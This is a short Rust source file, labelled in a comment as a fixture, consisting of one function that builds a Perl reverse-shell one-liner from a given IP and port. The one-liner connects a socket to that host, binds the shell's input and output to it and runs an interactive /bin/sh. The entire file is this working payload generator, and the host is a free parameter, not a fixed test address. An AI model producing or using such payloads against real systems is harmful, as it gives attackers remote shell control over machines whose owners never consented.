// Fixture: a Rust payload generator holding a Perl socket reverse shell. The
// test address is a documentation range (TEST-NET-3).
pub fn perl_shell(ip: &str, port: u16) -> String {
    format!(
        "perl -e 'use Socket;socket(S,2,1,0);connect(S,pack_sockaddr_in({},inet_aton(\"{}\")));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\")'",
        port, ip
    )
}
